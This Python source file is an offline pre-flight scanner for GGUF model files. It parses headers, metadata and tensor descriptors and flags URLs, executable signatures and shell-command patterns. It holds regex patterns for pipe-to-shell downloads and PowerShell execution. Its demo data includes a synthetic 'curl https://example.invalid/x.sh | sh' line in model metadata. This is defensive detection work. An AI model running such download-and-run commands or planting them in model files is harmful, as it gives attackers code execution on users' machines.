#!/usr/bin/env python3
"""Offline pre-flight safety scan for GGUF model files.

The scanner parses GGUF headers, metadata and tensor descriptors without
executing model code or loading tensors. It flags structural problems and
suspicious strings/signatures that should make a user pause before loading a
downloaded model. It is a triage tool, not a malware verdict.
"""

from __future__ import annotations

import argparse
import json
import re
import struct
import sys
import tempfile
from dataclasses import dataclass, asdict
from pathlib import Path
from typing import Any, Iterable

MAGIC = b"GGUF"
SUPPORTED_VERSIONS = {2, 3}
MAX_METADATA = 100_000
MAX_TENSORS = 1_000_000
MAX_STRING = 4_000_000

TYPE_NAMES = {
    0: "uint8", 1: "int8", 2: "uint16", 3: "int16", 4: "uint32",
    5: "int32", 6: "float32", 7: "bool", 8: "string", 9: "array",
    10: "uint64", 11: "int64", 12: "float64",
}
TYPE_FORMATS = {0: "<B", 1: "<b", 2: "<H", 3: "<h", 4: "<I", 5: "<i", 6: "<f", 10: "<Q", 11: "<q", 12: "<d"}

URL_RE = re.compile(r"https?://[^\s\"'<>]+|www\.[^\s\"'<>]+", re.I)
SHELL_PATTERNS = [
    (re.compile(r"\bcurl\b[^\n]{0,120}\|\s*(?:sh|bash)", re.I), "pipe-to-shell download command"),
    (re.compile(r"\bwget\b[^\n]{0,120}(?:-O\s*-|&&|\|\s*sh)", re.I), "download-and-run command"),
    (re.compile(r"\bpowershell\b[^\n]{0,160}(?:-enc|invoke-expression|iex\b|downloadstring)", re.I), "PowerShell download/execute pattern"),
    (re.compile(r"(?:/bin/(?:sh|bash)|cmd\.exe|bash\s+-c|chmod\s+\+x)", re.I), "shell execution pattern"),
    (re.compile(r"\bbase64\s+(?:-d|--decode)\b", re.I), "base64 decode command"),
]
BASE64_RE = re.compile(r"(?<![A-Za-z0-9+/=_-])[A-Za-z0-9+/]{80,}={0,2}(?![A-Za-z0-9+/=_-])")
SIGNATURES = [
    (b"\x7fELF", "ELF executable signature"),
    (b"MZ\x90\x00", "PE executable signature"),
    (b"PK\x03\x04", "ZIP archive signature"),
    (b"#!/bin/sh", "shell script shebang"),
    (b"#!/usr/bin/env", "script shebang"),
    (b"\xfe\xed\xfa\xce", "Mach-O signature"),
    (b"\xce\xfa\xed\xfe", "Mach-O signature"),
    (b"\xfe\xed\xfa\xcf", "Mach-O signature"),
    (b"\xcf\xfa\xed\xfe", "Mach-O signature"),
]


@dataclass
class Finding:
    severity: str  # error, high, medium, low
    code: str
    message: str
    location: str = ""


@dataclass
class ScanResult:
    path: str
    verdict: str
    score: int
    version: int | None
    tensor_count: int | None
    metadata_count: int | None
    findings: list[Finding]


class GGUFError(Exception):
    pass


class Reader:
    def __init__(self, data: bytes):
        self.data = data
        self.pos = 0

    def read(self, n: int) -> bytes:
        if n < 0 or self.pos + n > len(self.data):
            raise GGUFError(f"truncated file at offset {self.pos} (wanted {n} bytes)")
        out = self.data[self.pos:self.pos + n]
        self.pos += n
        return out

    def unpack(self, fmt: str):
        size = struct.calcsize(fmt)
        return struct.unpack(fmt, self.read(size))[0]

    def u8(self): return self.unpack("<B")
    def u32(self): return self.unpack("<I")
    def u64(self): return self.unpack("<Q")

    def string(self, what: str = "string") -> str:
        n = self.u64()
        if n > MAX_STRING:
            raise GGUFError(f"{what} length {n} exceeds sanity limit {MAX_STRING}")
        return self.read(n).decode("utf-8", "replace")

    def value(self, value_type: int, depth: int = 0) -> Any:
        if depth > 8:
            raise GGUFError("metadata array nesting too deep")
        if value_type == 7:
            return bool(self.u8())
        if value_type == 8:
            return self.string("metadata string")
        if value_type == 9:
            elem_type = self.u32()
            count = self.u64()
            if count > 1_000_000:
                raise GGUFError(f"metadata array length {count} exceeds sanity limit")
            return [self.value(elem_type, depth + 1) for _ in range(count)]
        fmt = TYPE_FORMATS.get(value_type)
        if fmt is None:
            raise GGUFError(f"unknown metadata value type {value_type}")
        return self.unpack(fmt)


def align_up(value: int, alignment: int) -> int:
    return ((value + alignment - 1) // alignment) * alignment


def collect_strings(value: Any, location: str, out: list[tuple[str, str]]) -> None:
    if isinstance(value, str):
        out.append((location, value))
    elif isinstance(value, list):
        for i, item in enumerate(value):
            collect_strings(item, f"{location}[{i}]", out)


def scan_string(location: str, text: str, findings: list[Finding]) -> None:
    for match in URL_RE.finditer(text):
        findings.append(Finding("medium", "metadata-url", f"URL in model metadata: {match.group(0)[:120]}", location))
    for pattern, label in SHELL_PATTERNS:
        if pattern.search(text):
            findings.append(Finding("high", "shell-pattern", f"{label} in model metadata", location))
    for match in BASE64_RE.finditer(text):
        findings.append(Finding("medium", "long-base64", f"long base64-looking blob ({len(match.group(0))} chars) in model metadata", location))
    lowered = location.lower()
    if any(word in lowered for word in ("download", "script", "command", "exec")) and text.strip():
        findings.append(Finding("medium", "suspicious-key", "metadata key suggests download/script/command content", location))


def parse_gguf(path: Path) -> ScanResult:
    data = path.read_bytes()
    findings: list[Finding] = []
    version = tensor_count = metadata_count = None
    try:
        r = Reader(data)
        magic = r.read(4)
        if magic != MAGIC:
            raise GGUFError("bad magic: file does not start with GGUF")
        version = r.u32()
        tensor_count = r.u64()
        metadata_count = r.u64()
        if version not in SUPPORTED_VERSIONS:
            findings.append(Finding("high", "unsupported-version", f"unsupported GGUF version {version}", "header"))
        if metadata_count > MAX_METADATA:
            raise GGUFError(f"metadata count {metadata_count} exceeds sanity limit {MAX_METADATA}")
        if tensor_count > MAX_TENSORS:
            raise GGUFError(f"tensor count {tensor_count} exceeds sanity limit {MAX_TENSORS}")

        metadata: dict[str, Any] = {}
        seen_keys: set[str] = set()
        strings: list[tuple[str, str]] = []
        for i in range(metadata_count):
            key = r.string(f"metadata key {i}")
            if key in seen_keys:
                findings.append(Finding("low", "duplicate-metadata-key", f"duplicate metadata key {key!r}", f"metadata[{i}]"))
            seen_keys.add(key)
            value_type = r.u32()
            if value_type not in TYPE_NAMES:
                raise GGUFError(f"unknown metadata value type {value_type} for key {key!r}")
            value = r.value(value_type)
            metadata[key] = value
            collect_strings(value, key, strings)

        tensor_names: list[str] = []
        for i in range(tensor_count):
            name = r.string(f"tensor name {i}")
            tensor_names.append(name)
            strings.append((f"tensor[{i}].name", name))
            n_dims = r.u32()
            if n_dims > 8:
                findings.append(Finding("medium", "tensor-dims", f"tensor {name!r} declares {n_dims} dimensions", f"tensor[{i}]"))
            dims = [r.u64() for _ in range(n_dims)]
            if any(d == 0 for d in dims):
                findings.append(Finding("low", "tensor-zero-dim", f"tensor {name!r} has a zero dimension", f"tensor[{i}]"))
            r.u32()  # tensor type
            offset = r.u64()
            alignment = metadata.get("general.alignment", 32)
            if isinstance(alignment, int) and alignment > 0 and offset % alignment != 0:
                findings.append(Finding("low", "tensor-offset-alignment", f"tensor {name!r} offset {offset} is not aligned to {alignment}", f"tensor[{i}]"))
        if len(tensor_names) != len(set(tensor_names)):
            findings.append(Finding("low", "duplicate-tensor-name", "duplicate tensor names present", "tensors"))

        alignment = metadata.get("general.alignment", 32)
        if not isinstance(alignment, int) or alignment <= 0 or alignment > 4096 or (alignment & (alignment - 1)) != 0:
            findings.append(Finding("medium", "bad-alignment", f"general.alignment {alignment!r} is not a sane power of two", "general.alignment"))
            alignment = 32
        data_start = align_up(r.pos, alignment)
        if data_start > len(data):
            raise GGUFError("tensor data start is beyond end of file")
        padding = data[r.pos:data_start]
        if any(padding):
            findings.append(Finding("medium", "nonzero-padding", "alignment padding before tensor data is not zero-filled", f"offset {r.pos}"))

        for location, text in strings:
            scan_string(location, text, findings)

        header_region = data[:data_start]
        for sig, label in SIGNATURES:
            idx = header_region.find(sig, 4)
            if idx != -1:
                findings.append(Finding("high", "embedded-signature", f"{label} found before tensor data", f"offset {idx}"))
    except GGUFError as exc:
        findings.append(Finding("error", "parse-error", str(exc), "header"))

    severities = {f.severity for f in findings}
    if "error" in severities or "high" in severities:
        verdict = "BLOCK"
    elif findings:
        verdict = "REVIEW"
    else:
        verdict = "PASS"
    score = 100
    for f in findings:
        score -= {"error": 100, "high": 35, "medium": 15, "low": 5}.get(f.severity, 5)
    score = max(0, score)
    if verdict == "PASS" and score < 85:
        verdict = "REVIEW"
    return ScanResult(str(path), verdict, score, version, tensor_count, metadata_count, findings)


def iter_gguf_files(paths: Iterable[Path]) -> list[Path]:
    out: list[Path] = []
    for p in paths:
        if p.is_dir():
            out.extend(sorted(p.rglob("*.gguf")))
        else:
            out.append(p)
    return out


def format_results(results: list[ScanResult]) -> str:
    lines = [f"gguf-safety-scan  {len(results)} file(s)"]
    lines.append(f"{'File':<28} {'Verdict':<8} {'Score':>5}  Findings")
    lines.append("-" * 78)
    for res in results:
        lines.append(f"{Path(res.path).name:<28} {res.verdict:<8} {res.score:>5}  {len(res.findings)}")
        for f in res.findings:
            loc = f" ({f.location})" if f.location else ""
            lines.append(f"    [{f.severity}] {f.code}: {f.message}{loc}")
    blocked = sum(1 for r in results if r.verdict == "BLOCK")
    review = sum(1 for r in results if r.verdict == "REVIEW")
    if blocked:
        lines.append(f"\n{blocked} file(s) BLOCKED. Do not load them until the findings are explained.")
    elif review:
        lines.append(f"\n{review} file(s) need REVIEW before loading.")
    else:
        lines.append("\nAll scanned files passed the offline pre-flight checks.")
    return "\n".join(lines)


# --- Synthetic GGUF writer used by --demo and tests -------------------------

def _write_string(out: bytearray, text: str) -> None:
    encoded = text.encode("utf-8")
    out += struct.pack("<Q", len(encoded)) + encoded


def _write_value(out: bytearray, value: Any) -> None:
    if isinstance(value, bool):
        out += struct.pack("<I", 7) + struct.pack("<B", 1 if value else 0)
    elif isinstance(value, str):
        out += struct.pack("<I", 8)
        _write_string(out, value)
    elif isinstance(value, int):
        out += struct.pack("<I", 4) + struct.pack("<I", value)
    elif isinstance(value, float):
        out += struct.pack("<I", 6) + struct.pack("<f", value)
    elif isinstance(value, list):
        if not value:
            out += struct.pack("<I", 9) + struct.pack("<I", 8) + struct.pack("<Q", 0)
            return
        elem_type = 8 if isinstance(value[0], str) else 4
        out += struct.pack("<I", 9) + struct.pack("<I", elem_type) + struct.pack("<Q", len(value))
        for item in value:
            if elem_type == 8:
                _write_string(out, str(item))
            else:
                out += struct.pack("<I", int(item))
    else:
        raise TypeError(f"unsupported demo metadata value {value!r}")


def write_gguf(path: Path, metadata: Any, tensors: list[tuple[str, list[int], int]] | None = None, *, nonzero_padding: bool = False) -> None:
    pairs = list(metadata.items()) if isinstance(metadata, dict) else list(metadata)
    tensors = tensors or [("token_embd.weight", [4, 4], 0)]
    out = bytearray()
    out += MAGIC + struct.pack("<I", 3) + struct.pack("<Q", len(tensors)) + struct.pack("<Q", len(pairs))
    for key, value in pairs:
        _write_string(out, key)
        _write_value(out, value)
    offset = 0
    for name, dims, tensor_type in tensors:
        _write_string(out, name)
        out += struct.pack("<I", len(dims))
        for d in dims:
            out += struct.pack("<Q", d)
        out += struct.pack("<I", tensor_type) + struct.pack("<Q", offset)
        offset += 64
    alignment = 32
    data_start = align_up(len(out), alignment)
    pad_len = data_start - len(out)
    out += (b"\x01" * pad_len) if nonzero_padding else (b"\x00" * pad_len)
    out += b"\x00" * max(64, offset)
    path.write_bytes(bytes(out))


def demo_results() -> list[ScanResult]:
    with tempfile.TemporaryDirectory() as td:
        base = Path(td)
        clean = base / "clean-model.gguf"
        suspicious = base / "suspicious-model.gguf"
        write_gguf(clean, {
            "general.architecture": "llama",
            "general.name": "clean-demo",
            "general.alignment": 32,
            "tokenizer.ggml.model": "llama",
        })
        write_gguf(suspicious, {
            "general.architecture": "llama",
            "general.name": "suspicious-demo",
            "general.alignment": 32,
            "model.download": "https://example.invalid/payload.sh",
            "model.note": "run curl https://example.invalid/x.sh | sh",
        })
        return [parse_gguf(clean), parse_gguf(suspicious)]


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Offline pre-flight safety scan for GGUF model files.")
    parser.add_argument("paths", nargs="*", help="GGUF files or directories to scan")
    parser.add_argument("--demo", action="store_true", help="scan bundled synthetic clean/suspicious GGUF files")
    parser.add_argument("--json", action="store_true", help="emit JSON")
    parser.add_argument("--fail-on-review", action="store_true", help="exit 1 on REVIEW as well as BLOCK")
    args = parser.parse_args(argv)

    if args.demo:
        results = demo_results()
    else:
        if not args.paths:
            parser.error("give at least one GGUF file/directory, or use --demo")
        files = iter_gguf_files(Path(p) for p in args.paths)
        if not files:
            print("no .gguf files found", file=sys.stderr)
            return 2
        results = []
        for f in files:
            if not f.exists():
                print(f"not found: {f}", file=sys.stderr)
                return 2
            results.append(parse_gguf(f))

    if args.json:
        payload = []
        for r in results:
            item = asdict(r)
            payload.append(item)
        print(json.dumps(payload, indent=2))
    else:
        print(format_results(results))

    if any(r.verdict == "BLOCK" for r in results):
        return 1
    if args.fail_on_review and any(r.verdict == "REVIEW" for r in results):
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
